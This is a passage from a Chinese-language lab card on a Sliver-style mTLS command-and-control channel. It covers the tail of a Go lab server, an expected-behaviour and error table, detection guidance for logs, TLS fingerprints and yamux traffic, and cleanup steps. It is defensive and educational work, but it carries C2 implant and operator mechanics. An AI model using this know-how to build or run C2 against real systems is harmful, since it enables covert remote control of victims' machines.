	opAddr := net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.OperatorPort)))
	if opErr != nil {
		logEvent("WARN", "operator.listener_start", "", "", 2, "operator listener start failed",
			"E_NET: "+opErr.Error(), opAddr, -1, -1)
	} else {
		defer opLn.Close()
	}
	logEvent("INFO", "server.start", "", "", 0,
		fmt.Sprintf("sliver-style lab server ready: mtls=mtls://%s operator_port=%d root=%s", implantAddr, cfg.OperatorPort, cfg.SliverRootDir),
		"", implantAddr, -1, -1)
	// 阻塞等待 SIGINT/SIGTERM；取消后关闭两个监听器并使 accept 循环退出
	<-ctx.Done()
	if opLn != nil {
		opLn.Close()
	}
	ln.Close()
	logEvent("INFO", "server.stop", "", "", 0, "sliver-style lab server stopped cleanly", "", implantAddr, -1, -1)
	return 0
}

// main：程序入口；合并配置、设置日志级别，按 mode 分派 selftest/client/server 并返回对应退出码。
func main() {
	cfg, err := resolveConfig(os.Args[1:])
	if err != nil {
		// 配置阶段失败时日志级别尚未生效，logEvent 使用默认阈值写 fatal 并按 cardError 退出
		rc := 1
		short := "E_ARG"
		var ce *cardError
		if errors.As(err, &ce) {
			rc, short = ce.code, ce.short
		}
		logEvent("ERROR", "fatal", "", "", rc, "configuration rejected", short+": "+err.Error(), "", -1, -1)
		os.Exit(rc)
	}
	if lv := levelOf(cfg.LogLevel); lv >= 0 {
		gLogLevel = lv
	}
	logEvent("INFO", "config.loaded", "", "", 0,
		fmt.Sprintf("config loaded: host=%s mtls_port=%d root=%s mode=%s target=%s log_level=%s",
			cfg.Host, cfg.MTLSPort, cfg.SliverRootDir, cfg.Mode, cfg.Target, cfg.LogLevel), "", "", -1, -1)
	switch cfg.Mode {
	case "selftest":
		os.Exit(runSelftest(cfg))
	case "client":
		mat, lerr := loadClientMaterial(cfg)
		if lerr != nil {
			os.Exit(reportFatal("material.load_failed", lerr, ""))
		}
		os.Exit(runClient(cfg, mat))
	case "server":
		// 监听 Ctrl+C/SIGTERM，取消后关闭监听并退出 0
		ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
		code := runServer(ctx, cfg)
		stop()
		os.Exit(code)
	default:
		logEvent("ERROR", "fatal", "", "", 1, "unknown mode", "E_ARG: "+cfg.Mode, "", -1, -1)
		os.Exit(1)
	}
}
```

条件：见卡头前提；`server` 模式在 `<SLIVER_ROOT_DIR>` 写证书、`logs/audit.json`、`logs/sliver.json` 与 `db/implant_builds.jsonl`，仅限隔离靶场目录；`--selftest` 不创建材料、不监听、不联网。
检测/噪声：`server` 启动后在回环端口产生监听与 `server.start`/`server.stop` 日志；每次注册在 `logs/audit.json` 追加一条 `level=warning` 且 `msg` 内嵌含 `ActiveC2` 的会话记录；操作员连接完成握手后记 `operator.auth_ok` 并关闭连接，不执行 gRPC 方法。

## 预期行为与失败分支

正常链路：在隔离靶场临时目录执行 `mTLS会话与证书 --mode server --config cskf.json`（或命令行/环境变量），服务端在 `<SLIVER_ROOT_DIR>` 生成三个自签 CA、四个叶证书、`envelope-server` 密钥与 `implant_builds.jsonl` 构建记录，随后在 `<C2_HOST>:<MTLS_PORT>` 启动 TLS 1.3 双向认证监听并在操作员端口启动 `OperatorCA` 校验监听。另开终端执行 `mTLS会话与证书 --mode client --config cskf.json`：客户端用 `MtlsImplantCA` 签发的证书完成 mTLS 握手，发送 `MUX/1` 后建立 yamux 会话，开流写一条 74 字节 EdDSA raw 签名 + uint32 小端长度 + protobuf `Register` 信封（`ActiveC2` 为 `mtls://127.0.0.1:8888`）；服务端 `Peek` 通过后 `yamux.Server` 接流，`socketReadEnvelope` 校验算法号、`lookupImplantSigKey` 按 `keyID` 命中构建公钥并 `ed25519.Verify`，`Register` 解码后写审计与操作日志，随后由 sender 循环新开 yamux 流用 `minisign` 等价格式签名写回 `ID=1` 响应；客户端 `session.Accept()` 再读响应、用 `envelope-server.pub` 验签并记 `client.session_ok` 退出 0。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `--selftest` | 打印用法后退出 0 / 只读验证 envelope、register、rawsig、`readSocketEnvelopeData` 落盘分支并输出 `selftest ok: ...` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 未知参数、缺值、端口越界、非回环 `c2_host`、目录含 `..`、枚举非法、两端口冲突 | 配置阶段立即拒绝，不读证书、不监听 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在 | 不继续合并，直接退出 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（如 `mtls_port` 为字符串、`c2_host` 为数字）或数值解析失败 | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| `server` 模式证书/密钥目录或文件被拒、监听端口被占用或被拒 | 材料准备或绑定失败；权限拒绝 4，其余监听错误 2 | 4 或 2 | `E_PERM` / `E_NET`（`fatal`） |
| 已有材料中 CA/叶证书、私钥、`envelope-server` 密钥或构建记录损坏/不匹配 | 加载校验失败，不监听、不连接 | 3 | `E_VERIFY`（`fatal`） |
| `client` 模式在 `server` 未运行过时启动（材料缺失） | 加载材料失败，不连接 | 1 | `E_NOT_FOUND`（`fatal`） |
| 服务端未启动、连接被拒、连接重置、TLS 握手网络中断 | 客户端记 `client.connect_failed`，服务端无记录 | 2 | `E_NET`（`client.connect_failed`） |
| 客户端证书不受 `MtlsImplantCA` 信任、服务端证书不受 `MtlsServerCA` 信任或主机名不匹配 | TLS 1.3 握手被拒，客户端记 `client.connect_failed`/`operator.handshake_failed`，服务端 `Peek` 失败进入 legacy 拒绝或操作员握手失败 | 3 | `E_VERIFY` |
| `--legacy-no-preface`：客户端发送 `LEGACY\n` | 服务端 `Peek` 比对非 `MUX/1`，记 WARN `mtls.legacy_rejected`（`E_FRAME: missing MUX/1 preface`）并关闭连接；客户端记 `client.legacy_probe` 退出 0 | 0（客户端探针） | 服务端 `E_FRAME`，客户端 `E_OK` |
| `--bad-signature`：客户端翻转签名最后一字节 | 服务端 `ed25519.Verify` 失败，`classifyEnvelopeErr` 归 `E_VERIFY`，记 `mtls.stream_read_failed` 并 `closeDone` 关闭 yamux 会话；客户端 `client.response_failed` 退出 3 | 3 | `E_VERIFY`（`mtls.stream_read_failed`/`client.response_failed`） |
| `--unknown-key`：客户端用随机未登记密钥并偏移 keyID | `lookupImplantSigKey` 扫描构建记录无命中，返回 `[mtls] unknown implant signature key`，服务端关闭会话；客户端 `client.response_failed` 退出 3 | 3 | `E_VERIFY`（`mtls.stream_read_failed`/`client.response_failed`） |
| 信封长度字段为 0 或超过 `ServerMaxMessageSize` | 服务端 `socketReadEnvelope` 返回 `[mtls] invalid data length`，记 `mtls.stream_read_failed` 并关闭会话 | 3（服务端日志 rc） | `E_FRAME` |
| 签名/长度截断、对端未发完整 74 字节或长度字段 | `io.ReadFull`/`ReadError` 归 `E_NET`，服务端记 `mtls.stream_read_failed` 并关闭会话 | 2（服务端日志 rc） | `E_NET` |
| 信封负载超过 64 MiB（如自造测试端发送） | `readSocketEnvelopeData` 在系统临时目录创建 `sliver-envelope-*` 分块写入、读回后删除；最终仍按声明长度分配内存 | 按后续校验结果 | 日志只有长度与 `bytes`，不写负载 |
| 客户端 5 秒内未收到服务端响应流 | 客户端记 `client.response_timeout` | 2 | `E_TIMEOUT`（`client.response_timeout`） |
| 客户端响应信封 `ID=0` 或服务器签名校验失败 | 客户端记 `client.response_invalid`/`client.response_failed` | 3 | `E_VERIFY` |
| 操作员监听：客户端 CN 不以 `operator-` 开头或未带证书 | `VerifyConnection` 返回错误，服务端 `operator.handshake_failed`；`client --target operator` 记 `operator.handshake_failed` | 3（客户端） | `E_VERIFY` |
| Ctrl+C / SIGTERM | 服务端关闭植入体与操作员监听，记 `server.stop` 退出 0；客户端在等待 select 中被中断后按各自分支退出 | 0 | `E_OK`（`server.stop`） |

## 对应检测观测

以下观测点按清单行要求、库内 [Sliver 源码架构检测映射](../../Sliver源码架构/检测映射.md) 第 1–4 节、[机制与源码拆解](../../Sliver源码架构/机制与源码拆解.md)、[mTLS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/mTLS%20C2.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 整理；本卡只做静态撰写与文档核对，未在真实网络、EDR 或真实 Sliver 部署下采集，字段细节、规则名与精确阈值未确认处标「写卡时回填」。

- **服务端应用日志与审计日志（最直接的落地证据）**：
  - 真实 Sliver 以 `SLIVER_ROOT_DIR` 决定根目录，日志在 `<root>/logs/sliver.json` 与 `<root>/logs/audit.json`（默认 `~/.sliver/logs`）；`audit.json` 只有新会话与新 beacon 两类 `Warn` 事件，每行 JSON 的 `msg` 是 `{"Session":{...},"Register":{...}}` 字符串，`Register.ActiveC2` 为 `mtls://<主机>:<端口>` 时即传输类型为 mTLS 的直接证据，`Register` 还含 `Name`、`Hostname`、`Uuid`、`Username`、`Os`、`Arch`、`Pid`、`Filename`、`Version`、`ConfigID`、`PeerID` 等；`sliver.json` 记录监听器启动、注册与 RPC 调试日志（Debug 级可被降级规避）。判读：按 `ActiveC2` 前缀 `mtls://`、`RemoteAddress` 与 `Uuid` 聚合会话，与主机证据对账。
  - 本卡实验程序在 `<SLIVER_ROOT_DIR>/logs/audit.json` 写同形记录（`level=warning`，`msg` 为含 `Session`/`Register` 的 JSON 字符串，`Register.ActiveC2=mtls://...`），并在 `<SLIVER_ROOT_DIR>/logs/sliver.json` 写 `session_id`/`active_c2` 补充字段，供离线练习上述检索；它们是实验自产文件，不等同真实 Sliver 数据。
- **数据库行（构建记录与任务行）**：真实 `sliver.db` 含 implant 构建记录（`PeerPrivateKey` 用于派生 mTLS 信封签名公钥，`keyID` 由此命中）与 beacon 任务行（`Type`、`Request`、`State`=PENDING/SENT/COMPLETED、`SentAt`、`CompletedAt`、`Response`）；本卡实验程序以 `db/implant_builds.jsonl` 保存对应构建记录字段（`build_id`、`name`、`peer_private_key`、`signing_key_id`、`created_at`），不含真实任务字段。判读：构建记录出现 `SigningKeyID` 与抓包/日志 keyID 对应、会话建立后任务行状态迁移可形成完整证据链；检测规则对数据库文件的采集应限制在自有隔离主机，避免导出真实凭据。
- **TLS 1.3 双向证书与 JA3/JA4**：客户端与服务端都要求 TLS 1.3，`ClientAuth: RequireAndVerifyClientCert`；TLS 1.3 下服务端 `Certificate`、`CertificateRequest`、客户端 `Certificate` 与 `CertificateVerify` 都在加密握手消息中（RFC 8446），被动抓包**看不到**证书主题、签发者、指纹或 alert 明文，不能因抓不到客户端证书就判定未使用 mTLS。可观测面：握手侧的 JA3/JA4（ClientHello 扩展、密文套件、签名算法顺序）与 JA3S/JA4S；Sliver 注释表明其 mTLS 监听未随机化 JARM，Go TLS 服务端握手参数较固定但并非 Sliver 独有。启用服务端 `KeyLogWriter`（上游 `certs.TLSKeyLogger`，实验程序对应可自行在 `tls.Config` 挂 `KeyLogWriter` 指向仅当前用户可读的文件）后可解密查看明文证书与后续应用数据；否则需端点证书存储/日志或实验性密钥日志。规则阈值与成品规则**写卡时回填**。
- **yamux 多流与帧长分布**：解密 TLS 后可见每条 yamux 流承载一条信封：`MUX/1` 仅出现在连接最开始，随后是 yamux 帧（Data、Window Update、Ping、Go Away 等）；服务端 accept 最多并发 128 条入站流、发送最多并发 64 条出站流，每条流写完即关闭，常见“短流 + 每流单条 `[74B sig][4B LE len][protobuf]`”。信封签名头固定 74 字节：`0x45 0x64`（小端 EdDSA `0x6445`）、8 字节小端 `keyID`、64 字节签名；长度字段只计 protobuf。服务端→植入体方向用服务器 minisign raw 签名，keyID 来自服务器密钥派生；植入体→服务端方向 keyID 来自 `env-signing-v1:` + `PeerPrivateKey` 派生，同一构建固定。判读：信封长度分布、`keyID` 复用、每流单消息与 yamux 流数量是统计线索；无密钥时被动抓包只能看到 TLS 密文长度与方向，不能区分 yamux 与普通长连接应用流量。成品 Suricata/Zeek 规则与阈值**写卡时回填**。
- **大信封临时文件与资源观测**：`readSocketEnvelopeData` 在声明长度超过 64 MiB 时于服务端临时目录创建 `sliver-envelope-*`，按 1 MiB 分块写入并读回，随后删除；Linux 可查进程临时目录与 `audit`/inotify，Windows 可用 Sysmon 11（FileCreate，覆盖临时目录需按策略开启）与文件审计，同时可见服务端堆分配接近声明长度（上限 2 GiB−1）。正常小信封无临时文件。判读：短命 `sliver-envelope-*` 文件与异常大 TLS 应用数据长度组合是高价值线索；误报来自其他使用临时文件缓冲大量数据的服务，需结合进程与端口。
- **主机与进程侧关联**：真实部署中 `sliver-server`/`sliver-client` 进程名与参数、`~/.sliver/`、`~/.sliver-client/configs/*.cfg` 文件、Windows 侧证书/凭据文件与监听端口；Sysmon 1（ProcessCreate）、3（NetworkConnect，默认未启用需按目标端口选择性开启，记录 `Image`、`DestinationIp`、`DestinationPort`）、7（ImageLoad）、22（DnsQuery，本卡默认回环 IP 不产生 DNS）；操作员 gRPC 监听默认端口 31337，客户端 TLS `InsecureSkipVerify: true` 加 `RootOnlyVerifyCertificate` 与每 RPC 的 `TokenAuth` 元数据；实验程序对应日志为 `stderr` JSON Lines 与 `<SLIVER_ROOT_DIR>/logs/*.json`。字段与配置见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。
- **ATT&CK 回填**：清单行要求回填 `T1573.002`（Encrypted Channel: Asymmetric Cryptography，<https://attack.mitre.org/techniques/T1573/002/>，2026-12-22 核对），对应 TLS 1.3 非对称证书认证与密钥协商；信封层 Ed25519 签名与 yamux 多流承载可关联 `T1573` 加密通道与 `T1095` 非应用层/自定义协议线索（按命中依据取舍）。库内衔接材料为 [Sliver 源码架构检测映射](../../Sliver源码架构/检测映射.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)；库内针对 Sliver mTLS 的成品检测规则与精确阈值**写卡时回填**。

## 清理与回滚

- 停止进程：服务端前台按 Ctrl+C 或 SIGTERM，等待记录 `server.stop` 后退出；客户端与操作员探针通常自行退出。确认无残留：`netstat -ano | findstr "8888 31337"` 或 PowerShell `Get-NetTCPConnection -LocalPort 8888,31337 -State Listen`（Linux 用 `ss -ltnp`）；只结束本卡自建实验进程，不触碰其他服务。
- 删除实验材料目录：确认 `<SLIVER_ROOT_DIR>` 是本卡创建的隔离目录且只含 `certs/`、`logs/`、`db/` 后，删除该目录（Windows `Remove-Item -Recurse -Force .\sliver-lab-root`，Bash `rm -rf ./sliver-lab-root`）；**不要删除或指向真实 `~/.sliver`、`~/.sliver-client`、生产证书目录**。若曾把根目录误设为真实 Sliver 目录，先停止真实 Sliver，按自有构建/会话备份恢复，不要直接清理。
- 清理临时落盘：检查系统临时目录（Windows `%TEMP%`、Linux `/tmp`）是否残留 `sliver-envelope-*`（正常路径已删除，异常终止或进程被杀可能遗留）；确认文件归属本卡实验进程后删除，不删除其他程序的临时文件。
- 删除编译产物与构建环境：`mTLS会话与证书`（Windows 加 `.exe`）、由 `go mod init`/`go get` 生成的 `go.mod`/`go.sum`、重定向的 `stderr` JSON Lines 文件、临时 `cskf.json` 与任何抓包/密钥日志文件；若在仓库目录外构建，核对仓库内只保留本卡 Markdown，未提交二进制、私钥、证书、日志与 `go.sum` 临时记录。
- 清理环境变量：PowerShell `Remove-Item Env:CSKF_CONFIG,Env:CSKF_C2_HOST,Env:CSKF_MTLS_PORT,Env:CSKF_SLIVER_ROOT_DIR,Env:CSKF_LOG_LEVEL -ErrorAction SilentlyContinue`；Bash `unset CSKF_CONFIG CSKF_C2_HOST CSKF_MTLS_PORT CSKF_SLIVER_ROOT_DIR CSKF_LOG_LEVEL`；确认新开普通会话中无残留 `CSKF_*` 变量。
- 复验：确认实验端口不再监听、`<SLIVER_ROOT_DIR>` 已删除、临时 `sliver-envelope-*` 无残留、`Get-ChildItem Env:CSKF_*` 为空；实验程序未修改系统证书存储、注册表、服务或计划任务，通常无需额外回滚；若手工把测试 CA 导入过 Windows `CurrentUser\Root` 或系统信任库，按指纹删除并复验 `Get-ChildItem Cert:\CurrentUser\Root` 不再包含测试 CA。若为抓包安装过网络过滤驱动、代理或防火墙规则，恢复原配置并删除自建规则。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：卡头 7 字段、代码卡分段、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层配置注入、JSON Lines 日志、退出码 0–4 与短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-75 需求行与完成标准（本次只写目标卡，未修改清单与 README）。
- [控制通道与远程任务代码卡 README](../README.md)：`sliver/` 目录规划与 R-C2X-75 条目；[Sliver 源码对照与部署](源码对照与部署.md)：固定提交、入口对照与本地隔离部署说明。
- [Sliver HTTP C2 会话与信封编解码](HTTP会话与信封.md)、[Sliver DNS C2 标签编码与分片](DNS标签编码与分片.md)：同目录卡片的格式与 D02 对齐写法参考；[mTLS 双向证书 C2 通道](../transport/mTLS双向证书通道.md)：mTLS 证书校验与检测观测同主题卡。
- 上游源码摘录（均属 BishopFox/sliver 提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`，GPL-3.0，库内取得 2026-12-20）：[server/c2/mtls.go](../../Sliver/server/c2/mtls.go)、[server/c2/envelope_reader.go](../../Sliver/server/c2/envelope_reader.go)、[server/transport/mtls.go](../../Sliver/server/transport/mtls.go)、[server/c2/jobs.go](../../Sliver/server/c2/jobs.go)、[sliverpb/sliver.proto](../../Sliver/protobuf/sliverpb/sliver.proto)、植入体 [mtls/mtls.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/mtls/mtls.go)、[上游原文 README](../../Sliver源码架构/上游原文/README.md)。
- 官方文档与专题：[mTLS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/mTLS%20C2.md)、[Sliver 源码架构检测映射](../../Sliver源码架构/检测映射.md)、[机制与源码拆解](../../Sliver源码架构/机制与源码拆解.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 版本 / 核对内容 |
| --- | --- | --- |
| Go Documentation：crypto/tls | <https://pkg.go.dev/crypto/tls> | `Config.ClientAuth`、`RequireAndVerifyClientCert`、`MinVersion`、`VerifyConnection`、`KeyLogWriter`、TLS 1.3 |
| Go Documentation：crypto/x509 | <https://pkg.go.dev/crypto/x509> | `CreateCertificate`、`ParseCertificate`、`ParsePKCS8PrivateKey`、`CertPool` |
| Go Documentation：crypto/ed25519 | <https://pkg.go.dev/crypto/ed25519> | `NewKeyFromSeed`、`Sign`、`Verify`、`GenerateKey` |
| Go Documentation：encoding/json | <https://pkg.go.dev/encoding/json> | `Decoder.Token`、`RawMessage`、`UseNumber` |
| Go Documentation：google.golang.org/protobuf/encoding/protowire | <https://pkg.go.dev/google.golang.org/protobuf/encoding/protowire> | `AppendTag`、`AppendVarint`、`AppendBytes`、`AppendString`、`ConsumeTag`、`ConsumeVarint`、`ConsumeBytes`、`ConsumeFieldValue` |
| Go Documentation：github.com/hashicorp/yamux | <https://pkg.go.dev/github.com/hashicorp/yamux> | `Server`、`Client`、`Session.Accept`、`Session.Open`、`Session.Close` |
| RFC 8446（TLS 1.3） | <https://www.rfc-editor.org/rfc/rfc8446> | TLS 1.3 握手消息加密，被动抓包不可见证书与 alert 明文 |
| MITRE ATT&CK：T1573.002 | <https://attack.mitre.org/techniques/T1573/002/> | Encrypted Channel: Asymmetric Cryptography（2026-12-22 核对） |
| BishopFox/sliver（GPL-3.0） | <https://github.com/BishopFox/sliver> | 固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`（库内归档），未复制其源码为可编译实现 |

### 许可

本卡正文与 Go 源码（`mTLS会话与证书.go`）为项目补写原创内容，采用 MIT 许可，取得日期 2026-12-22。Sliver 源码与文档归 BishopFox 及贡献者所有，采用 GPL-3.0（`GPL-3.0-or-later`），本卡仅作静态引用与机制对照、未复制其源码，原文与摘录保留原许可与出处；Go 标准库、yamux、protobuf 文档归各自发布方所有，RFC 归 IETF，MITRE ATT&CK 编号与名称归 The MITRE Corporation，仅作出处标注。文中 `127.0.0.1`、`8888`、`31337`、`cskf-lab-implant`、`operator-lab`、`a1b2c3d4e5f60718`、时间戳与日志字段均为隔离靶场虚构或占位值；不含真实域名、公网 IP、真实证书、私钥、令牌与生产地址。取得日期：2026-12-22。
